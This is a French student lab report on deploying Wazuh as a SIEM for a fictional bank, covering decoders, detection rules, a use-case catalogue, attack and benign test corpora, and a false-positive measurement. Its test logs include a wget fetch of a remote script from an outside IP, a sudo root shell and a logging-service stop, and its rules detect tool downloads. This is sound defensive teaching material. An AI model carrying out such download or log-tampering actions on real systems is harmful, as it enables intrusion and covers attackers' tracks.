# Chapitre 12 - Journalisation centralisée et SIEM (Wazuh)

**CamTrust Bank - Catalogue de cas d'usage SIEM, règles Wazuh et mesure des faux positifs**

| | |
|---|---|
| Auteure | FOWA NJAMI MICHELLE ROSEE |
| Chapitre | 12 - Journalisation centralisée et SIEM (TP9.2, TP9.3, TP9.4 et exercice individuel) |
| Date | 24/12/2026 |
| Version | 1.0 |
| Outil | Wazuh 4.12.0 sur Ubuntu 24.04 (lab PNETLab `TP12`) |
| Dépôt du TP | https://github.com/michelleroseefowa/SECURITE-AVANCEE/tree/main/TP%2012-SECURITE |
| Guide de montage | https://github.com/michelleroseefowa/SECURITE-AVANCEE/blob/main/TP%2012-SECURITE/lab/GUIDE-MONTAGE.md |

## Sommaire

1. Introduction
2. Environnement de travail
3. Décodeurs, règles et catalogue des cas d'usage
4. Preuves de test des règles
5. Mesure des faux positifs (TP9.3)
6. Règles Sigma (TP9.4)
7. Les deux tableaux de bord
8. Limites du travail
9. Conclusion
Annexe A - Décodeurs et règles
Annexe B - Les deux tableaux de bord
Annexe C - Preuves de test et fichiers du dépôt

## 1. Introduction

CamTrust Bank veut rassembler les journaux de ses serveurs et de ses applications dans un
SIEM, puis détecter les scénarios d'attaque par des règles testées. Ce travail couvre les
quatre demandes du chapitre 12 : les six cas d'usage du TP9.2, la mesure des faux positifs
du TP9.3, les trois règles Sigma du TP9.4 et la règle VPN de l'exercice individuel.

Le lab est installé sur PNETLab. Le SIEM retenu est Wazuh 4.12.0. Toutes les règles
présentées ont été passées dans le moteur d'analyse de Wazuh (`wazuh-logtest` et manager en
fonction) et les preuves sont jointes.

Le dépôt GitHub du TP est ici :
https://github.com/michelleroseefowa/SECURITE-AVANCEE/tree/main/TP%2012-SECURITE
Le guide de montage (étapes PNETLab, installation de Wazuh, adressage) est dans
`lab/GUIDE-MONTAGE.md` :
https://github.com/michelleroseefowa/SECURITE-AVANCEE/blob/main/TP%2012-SECURITE/lab/GUIDE-MONTAGE.md

## 2. Environnement de travail

Le lab PNETLab (`http://172.23.102.138/`, lab `TP12`) contient un seul nœud QEMU :
Ubuntu 24.04.5 Server, adresse `10.0.137.233/24`, passerelle `10.0.137.1` (réseau NAT
`pnet_nat`). La VM a 2 processeurs, 4 Go de mémoire et 24 Go de disque. Wazuh 4.12.0 y est
installé en mode tout-en-un.

![Topologie du lab TP12](../lab/topologie-pnetlab.png)

Le manager lit les journaux locaux par `localfile` (pas d'agent, tout est sur la même
machine). Les alertes sont écrites dans `/var/ossec/logs/alerts/alerts.json`. La chaîne
complète, des journaux jusqu'à l'analyste N1, est décrite ci-dessous.

![Architecture SIEM CamTrust](../lab/architecture-wazuh.png)

| Source | Fichier collecté | Décodeur | Règles Wazuh utilisées |
|---|---|---|---|
| sshd, sudo, useradd, usermod | `/var/log/auth.log` | natif Wazuh + `camtrust-usermod` | 5715, 5402/5403/5407, 5902, 5763 |
| systemd | `/var/log/syslog` | natif Wazuh | 40700 |
| Portail VPN | `/var/log/camtrust/vpn.log` | `camtrust-vpn` | 100107, 100108 |
| Core banking (CBS) | `/var/log/camtrust/cbs.log` | `camtrust-cbs` | 100105, 100106 |
| auditd | `/var/log/audit/audit.log` | natif Wazuh | 80700 |

Configuration du manager (bloc ajouté à la fin de `/var/ossec/etc/ossec.conf`) :

```xml
<ossec_config>
  <localfile>
    <log_format>syslog</log_format>
    <location>/var/log/auth.log</location>
  </localfile>
  <localfile>
    <log_format>syslog</log_format>
    <location>/var/log/syslog</location>
  </localfile>
  <localfile>
    <log_format>syslog</log_format>
    <location>/var/log/camtrust/vpn.log</location>
  </localfile>
  <localfile>
    <log_format>syslog</log_format>
    <location>/var/log/camtrust/cbs.log</location>
  </localfile>
  <localfile>
    <log_format>audit</log_format>
    <location>/var/log/audit/audit.log</location>
  </localfile>
</ossec_config>
```

## 3. Décodeurs, règles et catalogue des cas d'usage

Trois décodeurs locaux ont été écrits pour les journaux que Wazuh ne connaît pas :
`camtrust-vpn` (VPN), `camtrust-cbs` (core banking) et `camtrust-usermod` (ajout d'un
compte au groupe sudo). Les autres sources sont décodées par le jeu natif de Wazuh et les
règles locales s'y rattachent par `if_sid` ou `if_matched_sid`.

Dix cas d'usage sont livrés. Ils vont de C12-01 à C12-10. Les règles 100107 et 100108 sont
des briques de corrélation du cas VPN (C12-10) : elles ne figurent pas au catalogue.

Deux versions des règles existent dans le dépôt : `local_rules.xml` (version naïve, avant
réglage, qui sert de point de départ à la mesure) et `local_rules.regle.xml` (version
réglée et livrée). Seule la version réglée est présentée dans le tableau ci-dessous.

| Identifiant de règle | Nom | Risque couvert | Technique ATT&CK | Sources nécessaires | Logique en une phrase | Gravité | Délai de prise en charge | Procédure de traitement | Faux positifs connus | Résultat du test | Propriétaire | Date de revue |
|---|---|---|---|---|---|---|---|---|---|---|---|---|
| 100101 / C12-01 | Connexion SSH réussie du compte root | Prise de contrôle par le compte root | T1078.003 | `/var/log/auth.log` (sshd, règle 5715) | Alerte si une session SSH root réussit, sauf depuis le saut de sauvegarde 10.0.137.10. | Élevée (8) | 30 min (heures ouvrées), 1 h (nuit) | Vérifier l'IP source et le ticket ; si non autorisé, retirer la clé, isoler l'hôte, couper la session. | Sauvegarde nocturne depuis 10.0.137.10 (exclue). | OK : 1 attaque détectée ; 0 alerte sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100102 / C12-02 | Élévation sudo vers un shell | Élévation de privilèges par shell | T1548.003 | `/var/log/auth.log` (sudo, règles 5402, 5403, 5407) | Alerte si sudo lance `/bin/bash`, `/bin/sh` ou `su`, sauf les scripts du compte svc-backup. | Élevée (9) | 30 min | Vérifier le demandeur et la commande ; bloquer le compte ; revoir les droits sudoers. | Scripts de sauvegarde de svc-backup (exception 100199). | OK : 1 attaque détectée ; 0 alerte sur le corpus bénin après exception. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100103 / C12-03 | Ajout d'un compte au groupe sudo | Persistance par compte à privilèges | T1098 | `/var/log/auth.log` (`usermod`, décodeur `camtrust-usermod`) | Alerte quand usermod ajoute un compte au groupe sudo. | Élevée (10) | 30 min | Vérifier le ticket ; retirer le compte du groupe ; changer son mot de passe. | Ajout par un outil de gestion de configuration (à déclarer). | OK : 1 attaque détectée ; 0 sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100104 / C12-04 | Arrêt d'un service de journalisation | Dissimulation (arrêt des journaux) | T1562.001 | `/var/log/syslog` (systemd, règle 40700) | Alerte si systemd arrête rsyslog, auditd ou journald. | Critique (12) | 15 min | Redémarrer le service ; identifier l'auteur et l'heure ; préserver les journaux restants. | Redémarrage planifié lors d'une mise à jour (ticket). | OK : 1 attaque détectée ; 0 sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100105 / C12-05 | Modification de bénéficiaire par API sans validation | Fraude bancaire (détournement de fonds) | T1657 | `/var/log/camtrust/cbs.log` (décodeur `camtrust-cbs`) | Alerte si `MODIF_BENEFICIAIRE` passe par l'API avec `validation=aucune`. | Moyenne (8) | 1 h | Vérifier avec le guichet et le client ; annuler la modification ; geler le compte. | Modifications validées par un superviseur (exclues). | OK : 1 attaque détectée ; 0 sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100106 / C12-06 | Virement hors plafond sans validation | Fraude bancaire (virement non autorisé) | T1657 | `/var/log/camtrust/cbs.log` (décodeur `camtrust-cbs`) | Alerte si un `VIREMENT` est hors plafond (`hors_plafond=true`) sans validation superviseur. | Critique (12) | 15 min | Appeler le superviseur ; bloquer le virement ; geler le compte et alerter le service conformité. | Virements hors plafond validés par un superviseur (exclus). | OK : 1 attaque détectée ; 0 sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100109 et 100110 / C12-10 | Échecs VPN répétés puis authentification réussie | Accès distant par compte compromis | T1078 | `/var/log/camtrust/vpn.log` (décodeur `camtrust-vpn`) | 100109 : 5 échecs VPN en 120 s depuis la même IP ; 100110 : succès VPN après ces échecs dans 300 s, sauf depuis 10.0.137.77. | Moyenne (8) puis Critique (12) | 1 h pour 100109, 15 min pour 100110 | Bloquer l'IP ; révoquer les sessions VPN du compte ; changer le mot de passe et vérifier l'usage. | Fautes de frappe du helpdesk depuis 10.0.137.77 (exclues). | OK : 1 échec répété (100109) et 1 succès après échecs (100110) détectés ; 0 sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100201 / C12-07 (SIG-01) | Force brute SSH | Obtention d'identifiants par force brute | T1110.001 | `/var/log/auth.log` (sshd, règle 5763) | Alerte quand Wazuh détecte une force brute SSH (8 échecs en 120 s), sauf depuis la sonde 10.0.137.50. | Élevée (10) | 30 min | Bloquer l'IP au pare-feu ; vérifier si un compte a réussi ; réinitialiser le mot de passe. | Sonde de supervision 10.0.137.50 (exclue) ; compte de service mal configuré. | OK : 1 attaque détectée ; 0 alerte sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100202 / C12-08 (SIG-02) | Création d'un compte local | Persistance par compte local | T1136.001 | `/var/log/auth.log` (useradd, règle 5902) | Alerte si useradd crée un compte avec un UID >= 1000 ; les comptes système sont ignorés. | Élevée (10) | 1 h | Vérifier avec les RH ; supprimer le compte s'il n'est pas autorisé ; chercher l'auteur. | Procédure d'arrivée RH planifiée ; installation d'un paquet (UID < 1000, exclu). | OK : 1 attaque détectée ; 0 alerte sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |
| 100203 / C12-09 (SIG-03) | Téléchargement d'un outil avec wget ou curl | Téléchargement d'outil (chaîne d'attaque) | T1105 | `/var/log/audit/audit.log` (EXECVE, règle 80700) | Alerte si wget ou curl est exécuté, sauf depuis le miroir interne mirror.camtrust.local. | Moyenne (8) | 1 h | Identifier l'hôte et le fichier ; analyser le fichier ; isoler l'hôte si besoin. | Mises à jour depuis le miroir interne (exclues) ; outil de diagnostic. | OK : 1 attaque détectée ; 0 alerte sur le corpus bénin. | RSSI CamTrust (SOC N1) | 24/06/2027 |

La gravité correspond au niveau de la règle Wazuh (0 à 15). La date de revue est fixée à
six mois. Le tableau existe aussi en version tableur dans
`production/01-catalogue-cas-usage.csv` (mêmes 13 colonnes).

## 4. Preuves de test des règles

Deux corpus ont été écrits pour tester les règles :

- `configs/tests/corpus-benin.log` : 49 événements d'activité légitime (VPN, virements,
  sauvegarde, comptes système, sonde de supervision, miroir interne) ;
- `configs/tests/corpus-attaque.log` : 25 événements, un scénario par cas d'usage, avec
  quelques contrôles négatifs.

Chaque événement a été envoyé à `/var/ossec/bin/wazuh-logtest` par le script
`configs/tests/mesure_fp.py`. Les sorties brutes sont dans `configs/preuves/`, et les
résultats ligne par ligne dans `configs/tests/resultats/apres-attaque.csv`.

| Cas d'usage | Règle | Niveau attendu | Résultat sur le corpus d'attaque | Preuve |
|---|---|---|---|---|
| C12-01 | 100101 | 8 | 1 alerte | `configs/preuves/cas-C12-01-100101-ssh-root.txt` |
| C12-02 | 100102 | 9 | 1 alerte | `configs/preuves/cas-C12-02-100102-sudo-shell.txt` |
| C12-03 | 100103 | 10 | 1 alerte | `configs/preuves/cas-C12-03-100103-usermod-sudo.txt` |
| C12-04 | 100104 | 12 | 1 alerte | `configs/preuves/cas-C12-04-100104-arret-journalisation.txt` |
| C12-05 | 100105 | 8 | 1 alerte | `configs/preuves/cas-C12-05-100105-beneficiaire-api.txt` |
| C12-06 | 100106 | 12 | 1 alerte | `configs/preuves/cas-C12-06-100106-virement-hors-plafond.txt` |
| C12-10 (échecs) | 100109 | 8 | 1 alerte | `configs/preuves/cas-C12-10-100109-echecs-vpn.txt` |
| C12-10 (succès) | 100110 | 12 | 1 alerte | `configs/preuves/cas-C12-10-100110-vpn-apres-echecs.txt` |
| C12-07 (SIG-01) | 100201 | 10 | 1 alerte | `configs/preuves/cas-C12-07-100201-sig01-force-brute.txt` |
| C12-08 (SIG-02) | 100202 | 10 | 1 alerte | `configs/preuves/cas-C12-08-100202-sig02-compte-local.txt` |
| C12-09 (SIG-03) | 100203 | 8 | 1 alerte | `configs/preuves/cas-C12-09-100203-sig03-wget-curl.txt` |

Total : 11 alertes sur 25 événements, les 10 cas d'usage sont couverts.

Quelques sorties brutes, telles quelles :

```
Dec 24 02:10:01 ubuntu-server sshd[4401]: Accepted password for root from 198.51.100.23 port 51234 ssh2
-> id: '100101'  level: '8'  CamTrust - Connexion SSH reussie du compte root depuis 198.51.100.23.

Dec 24 02:12:00 ubuntu-server sudo: jkouam : TTY=pts/1 ; PWD=/home/jkouam ; USER=root ; COMMAND=/bin/bash -i
-> id: '100102'  level: '9'  CamTrust - Elevation sudo vers un shell par jkouam.

Dec 24 02:13:00 ubuntu-server usermod[4500]: add 'jkouam' to group 'sudo'
-> id: '100103'  level: '10'  CamTrust - Ajout du compte jkouam au groupe sudo.

Dec 24 02:14:00 ubuntu-server systemd[1]: Stopping rsyslog.service - System Logging Service...
-> id: '100104'  level: '12'  CamTrust - Arret du service de journalisation systeme.

2026-12-24T02:15:10Z cbs-app01 MODIF_BENEFICIAIRE ref=MB990001 user=jkouam src=198.51.100.23 compte=CM21-0042 montant=0 canal=api beneficiaire=CM21-7781 hors_plafond=false validation=aucune
-> id: '100105'  level: '8'  CamTrust - Modification du beneficiaire du compte CM21-0042 via l'API par jkouam.

2026-12-24T02:16:20Z cbs-app01 VIREMENT ref=TX990002 user=jkouam src=198.51.100.23 compte=CM21-0042 montant=8500000 canal=web beneficiaire=CM21-7781 hors_plafond=true validation=aucune
-> id: '100106'  level: '12'  CamTrust - Virement hors plafond de 8500000 FCFA du compte CM21-0042 sans validation superviseur.

2026-12-24T02:20:19Z vpn-gw01 AUTH_FAIL user=mkouam src=198.51.100.23 method=password reason=bad_password
-> id: '100109'  level: '8'  CamTrust - Echecs d'authentification VPN repetes depuis 198.51.100.23.
2026-12-24T02:20:40Z vpn-gw01 AUTH_OK user=mkouam src=198.51.100.23 method=otp session=9c41d2
-> id: '100110'  level: '12'  CamTrust - Authentification VPN reussie pour mkouam apres plusieurs echecs depuis 198.51.100.23 : compte probablement compromis.

Dec 24 02:30:18 ubuntu-server sshd[4608]: Failed password for operateur from 203.0.113.9 port 42008 ssh2
-> id: '100201'  level: '10'  CamTrust (Sigma SIG-01) - Force brute SSH depuis 203.0.113.9.

Dec 24 02:35:00 ubuntu-server useradd[4700]: new user: name=maintenance, UID=1002, GID=1002, home=/home/maintenance, shell=/bin/bash, from=none
-> id: '100202'  level: '10'  CamTrust (Sigma SIG-02) - Creation du compte local maintenance.

type=EXECVE msg=audit(1766549720.552:5120): argc=3 a0="wget" a1="-qO" a2="http://198.51.100.23/a.sh"
-> id: '100203'  level: '8'  CamTrust (Sigma SIG-03) - Telechargement d'un outil via wget ou curl.
```

Contrôles négatifs : un SSH de `jkouam`, un `sudo apt update`, les échecs VPN du helpdesk
(10.0.137.77), les 8 échecs SSH de la sonde (10.0.137.50), les comptes système UID 998 et
999 et un téléchargement depuis le miroir interne ne déclenchent aucune règle du catalogue.
L'exception 100199 renvoie bien un niveau 0 pour le script `svc-backup`, et l'exception
100299 un niveau 0 pour le miroir interne.

En plus des tests unitaires, les journaux ont été rejoués sur la VM dans les fichiers
réellement collectés par le manager (`auth.log`, `syslog`, `camtrust/vpn.log`,
`camtrust/cbs.log`, `audit/audit.log`). Le manager a produit 38 alertes CamTrust, dont
13 alertes du catalogue (certaines règles ont été déclenchées deux fois par le rejeu). Ces
alertes sont exportées dans `configs/preuves/alertes-manager-camtrust.json` et servent de
données aux tableaux de bord.

## 5. Mesure des faux positifs (TP9.3)

La mesure suit la méthode demandée : on compte les alertes du catalogue produites sur le
corpus bénin avant le réglage, puis après le réglage. Un faux positif est une alerte du
catalogue sur un événement légitime.

| Mesure | Événements | Alertes catalogue | Faux positifs | Cas d'usage détectés |
|---|---|---|---|---|
| Avant réglage, corpus bénin | 49 | 15 | 15 | - |
| Après réglage, corpus bénin | 49 | 0 | 0 | - |
| Après réglage, corpus attaque | 25 | 11 | - | 10 / 10 |

La réduction est de 15 à 0 faux positif, soit **-100 %**.

| Règle | Cas | Faux positifs avant | Cause | Réglage appliqué | Faux positifs après |
|---|---|---|---|---|---|
| 100101 | C12-01 | 2 | Sauvegarde nocturne depuis 10.0.137.10 | Exclusion de l'IP (`srcip negate="yes"`) | 0 |
| 100102 | C12-02 | 2 | Scripts `/bin/bash /opt/backup/run.sh` de svc-backup | Exception niveau 0 (100199) | 0 |
| 100105 | C12-05 | 2 | Modifications validées par un superviseur | Filtre `validation=aucune` | 0 |
| 100106 | C12-06 | 3 | Virements validés par un superviseur | Filtre `validation=aucune` | 0 |
| 100109 | C12-10 | 1 | Fautes de frappe du helpdesk 10.0.137.77 | Exclusion de l'IP | 0 |
| 100201 | C12-07 | 1 | Sonde de supervision 10.0.137.50 | Exclusion de l'IP | 0 |
| 100202 | C12-08 | 2 | Comptes système UID 998 et 999 | Filtre `UID=\d\d\d\d` | 0 |
| 100203 | C12-09 | 2 | Miroir interne `mirror.camtrust.local` | Exception niveau 0 (100299) | 0 |

Le réglage ne crée pas de faux négatif : le corpus d'attaque déclenche toujours les
11 alertes et les 10 cas d'usage. Le détail des mesures est dans
`production/03-mesure-faux-positifs.md` et les fichiers CSV dans
`configs/tests/resultats/` (`avant-benin.csv`, `apres-benin.csv`, `apres-attaque.csv`).

## 6. Règles Sigma (TP9.4)

Trois règles Sigma ont été écrites pour les techniques les plus courantes, puis traduites
en règles Wazuh pour être testées sur le lab :

| Règle Sigma | Fichier | Technique | Équivalent Wazuh | Test |
|---|---|---|---|---|
| SIG-01 Force brute SSH | `configs/sigma/SIG-01-force-brute-ssh.yml` | T1110.001 | 100201 (C12-07) | 1 alerte sur le corpus d'attaque |
| SIG-02 Création de compte local | `configs/sigma/SIG-02-creation-compte-local.yml` | T1136.001 | 100202 (C12-08) | 1 alerte sur le corpus d'attaque |
| SIG-03 Téléchargement d'outil | `configs/sigma/SIG-03-telechargement-outil.yml` | T1105 | 100203 (C12-09) | 1 alerte sur le corpus d'attaque |

Exemple, la règle SIG-02 :

```yaml
title: Creation d'un compte local avec UID >= 1000
id: 4d7c1a10-1201-4c12-9e01-000000000002
status: experimental
description: Detection de useradd creant un compte avec un UID utilisateur.
author: FOWA NJAMI MICHELLE ROSEE
logsource:
  product: linux
  service: auth
detection:
  selection:
    program: useradd
    message|re: "UID=[0-9]{4,}"
  condition: selection
falsepositives:
  - Procedure d'arrivee RH planifiee
level: high
```

## 7. Les deux tableaux de bord

Les deux tableaux de bord ont été produits à partir des alertes réelles du manager
(`alerts.json`, 38 alertes CamTrust, dont 13 alertes du catalogue). L'interface web Wazuh
n'est pas démarrée sur la VM (4 Go de mémoire, l'indexeur et le dashboard ne tiennent pas
en même temps que le manager), donc les vues sont générées directement avec les
indicateurs demandés, à partir des mêmes données que celles que l'interface aurait
affichées. La définition de chaque panneau et de sa requête est dans
`configs/dashboards/definition-tableaux-de-bord.json`.

**Tableau de bord 1 - Vue analyste N1**

![Tableau de bord 1 - vue analyste N1](captures/tableau-de-bord-1-analyste-n1.png)

Alertes du catalogue par règle, répartition par gravité (critique, élevée, moyenne),
top des IP sources, dernières alertes et alertes par emplacement. Ce tableau sert à
traiter les alertes du jour dans l'ordre de gravité.

**Tableau de bord 2 - Faux positifs et santé des sources**

![Tableau de bord 2 - faux positifs et santé des sources](captures/tableau-de-bord-2-fp-sante-sources.png)

Compteurs (faux positifs restants, alertes catalogue, cas détectés, exceptions), rappel
de la mesure 15 -> 0 faux positif, alertes par emplacement, événements collectés par
source et état des sources (aucune source silencieuse : les 5 journaux alimentent le
manager).

## 8. Limites du travail

- Le lab ne contient qu'un nœud. Les journaux `auth.log`, `syslog` et `audit.log` sont les
  vrais journaux du serveur ; les journaux VPN et CBS sont simulés dans
  `/var/log/camtrust/` à partir des corpus du TP.
- La mesure des faux positifs porte sur les deux corpus du TP (49 + 25 événements). La
  semaine type du pack formateur (`lab/jeux-ACX401.1-M9/`, 3212 lignes, 16 événements
  étiquetés) est décrite dans `lab/JEUX-M9-NOTES.md` mais n'a pas été rejouée dans les
  règles du catalogue : ses sources et ses noms d'événements ne correspondent pas encore
  aux décodeurs CamTrust.
- L'interface web Wazuh (indexeur, Filebeat, dashboard) n'a pas été démarrée ; les deux
  tableaux de bord sont produits à partir des alertes du manager, pas par capture d'écran
  de l'interface.
- Les règles Sigma sont validées par leurs équivalents Wazuh. Le script de test Windows
  du pack formateur (`actions-test-sigma.ps1`) n'a pas été exécuté, faute de poste Windows
  dans le lab.

## 9. Conclusion

Le travail demandé est couvert : le SIEM Wazuh est installé et collecte 5 journaux, les
3 décodeurs locaux et les 10 cas d'usage sont écrits et testés, le catalogue tient en
13 colonnes, la mesure des faux positifs passe de 15 à 0 après huit réglages, et les trois
règles Sigma ont leur équivalent Wazuh testé. Les deux tableaux de bord sont livrés avec
les alertes réelles du manager. Pour la suite, le prochain travail utile est le rejeu de
la semaine type du pack formateur et le branchement de l'indexeur pour l'interface web.

## Annexe A - Décodeurs et règles

Fichiers livrés :

- `configs/wazuh/local_decoder.xml` : trois décodeurs locaux (`camtrust-vpn`,
  `camtrust-cbs`, `camtrust-usermod`).
- `configs/wazuh/local_rules.xml` : règles naïves (avant réglage), utilisées pour la
  mesure du TP9.3.
- `configs/wazuh/local_rules.regle.xml` : règles réglées et livrées (10 cas d'usage,
  briques VPN 100107 et 100108, exceptions niveau 0 100199 et 100299).
- `configs/wazuh/ossec.conf.extrait` : bloc de collecte des journaux à ajouter dans
  `/var/ossec/etc/ossec.conf`.
- `configs/sigma/` : les trois règles Sigma du TP9.4.

Décodeurs :

```xml
<decoder name="camtrust-vpn">
  <prematch>^\S+ vpn-gw0\d AUTH_</prematch>
</decoder>
<decoder name="camtrust-vpn">
  <parent>camtrust-vpn</parent>
  <regex offset="after_parent">^(\S+) user=(\S+) src=(\S+) method=(\S+)</regex>
  <order>vpn_action, vpn_user, srcip, vpn_method</order>
</decoder>

<decoder name="camtrust-cbs">
  <prematch>^\S+ cbs-app0\d </prematch>
</decoder>
<decoder name="camtrust-cbs">
  <parent>camtrust-cbs</parent>
  <regex offset="after_parent">^(\S+) ref=(\S+) user=(\S+) src=(\S+) compte=(\S+) montant=(\d+) canal=(\S+) beneficiaire=(\S+) hors_plafond=(\S+) validation=(\S+)$</regex>
  <order>cbs_action, cbs_ref, cbs_user, srcip, cbs_compte, cbs_montant, cbs_canal, cbs_beneficiaire, cbs_hors_plafond, cbs_validation</order>
</decoder>

<decoder name="camtrust-usermod">
  <program_name>^usermod$</program_name>
  <regex>^add '(\S+)' to group 'sudo'</regex>
  <order>srcuser</order>
</decoder>
```

Exemples de règles :

```xml
<rule id="100103" level="10">
  <decoded_as>camtrust-usermod</decoded_as>
  <description>CamTrust - Ajout du compte $(srcuser) au groupe sudo.</description>
  <mitre><id>T1098</id></mitre>
  <group>camtrust_comptes,</group>
</rule>

<rule id="100110" level="12" frequency="5" timeframe="300">
  <if_sid>100108</if_sid>
  <if_matched_sid>100107</if_matched_sid>
  <same_source_ip />
  <srcip negate="yes">10.0.137.77</srcip>
  <description>CamTrust - Authentification VPN reussie pour $(vpn_user) apres plusieurs echecs depuis $(srcip) : compte probablement compromis.</description>
  <mitre><id>T1078</id></mitre>
  <group>camtrust_vpn,</group>
</rule>
```

Remarques techniques utiles pour la relecture : le moteur de regex de Wazuh n'accepte pas
`.*` ni les groupes `(a|b)` ; les critères de contenu passent par `<regex>` ; les champs
statiques comme `srcip` ou `srcuser` se filtrent avec `<srcip negate="yes">` ou par une
règle d'exception de niveau 0 rattachée à la règle d'alerte.

## Annexe B - Les deux tableaux de bord

Voir la section 7 pour les images et les commentaires. Les données sources sont
`configs/preuves/alertes-manager-camtrust.json` (alertes du manager) et
`configs/tests/resultats/` (mesures). Le script qui produit les deux images est
`tools/tableaux_de_bord.py`. Les captures sont dans `livrable/captures/`.

| Panneau | Tableau | Type | Requête ou filtre |
|---|---|---|---|
| Alertes par règle | 1 | Histogramme | `rule.groups:camtrust` et `rule.id:(100101 ... 100203)`, regroupé par `rule.id` |
| Répartition par gravité | 1 | Anneau | `rule.groups:camtrust`, regroupé par `rule.level` (12, 9-10, 8) |
| Top IP sources | 1 | Barres | `rule.groups:camtrust`, terme `data.srcip` |
| Dernières alertes | 1 | Table | `rule.groups:camtrust`, colonnes heure, règle, description, `srcip` |
| Alertes par emplacement | 1 et 2 | Barres | `rule.groups:camtrust`, regroupé par `location` |
| Faux positifs restants | 2 | Compteur | alertes du catalogue sur `configs/tests/corpus-benin.log` |
| Mesure avant / après | 2 | Barres | 15 -> 0 faux positifs sur 49 événements bénins |
| Événements et santé des sources | 2 | Barres et table | comptage par `location` sur les 5 journaux |

## Annexe C - Preuves de test et fichiers du dépôt

- `configs/preuves/` : sorties brutes `wazuh-logtest` des deux corpus, 11 extraits
  `cas-*.txt` (un par règle déclenchée), alertes réelles du manager en JSON et CSV.
- `configs/tests/` : corpus bénin et attaque, script `mesure_fp.py`, résultats CSV
  (avant/après).
- `configs/wazuh/` : décodeurs et règles.
- `configs/sigma/` : trois règles Sigma.
- `configs/dashboards/` : définition des tableaux de bord.
- `lab/` : guide de montage, schémas, notes sur le pack formateur M9.
- `livrable/` : ce rapport (MD, HTML, DOCX) et `production/` (catalogue, preuves, mesure,
  tableaux de bord).
- `tools/` : conversions du rapport et génération des tableaux de bord.

Dépôt du TP :
https://github.com/michelleroseefowa/SECURITE-AVANCEE/tree/main/TP%2012-SECURITE

Guide de montage :
https://github.com/michelleroseefowa/SECURITE-AVANCEE/blob/main/TP%2012-SECURITE/lab/GUIDE-MONTAGE.md

## Grille d'évaluation (estimation personnelle)

| Critère | Points | Ce qui est livré | Estimation |
|---|---|---|---|
| Couverture | 4 | 10 cas d'usage (6 du TP9.2, VPN, 3 Sigma), 13 colonnes exactes | 4 / 4 |
| Qualité technique | 6 | Règles, décodeurs et exceptions testés dans Wazuh 4.12, 10/10 cas détectés | 5,5 / 6 |
| Exploitabilité | 5 | Procédure, délai, propriétaire, revue renseignés ; deux tableaux de bord | 4,5 / 5 |
| Mesure | 3 | Mesure avant/après chiffrée (15 -> 0 faux positif) | 3 / 3 |
| Présentation | 2 | Rapport MD/HTML/DOCX, schémas, captures, guide de montage | 2 / 2 |
| **Total** | **20** | | **19 / 20** |
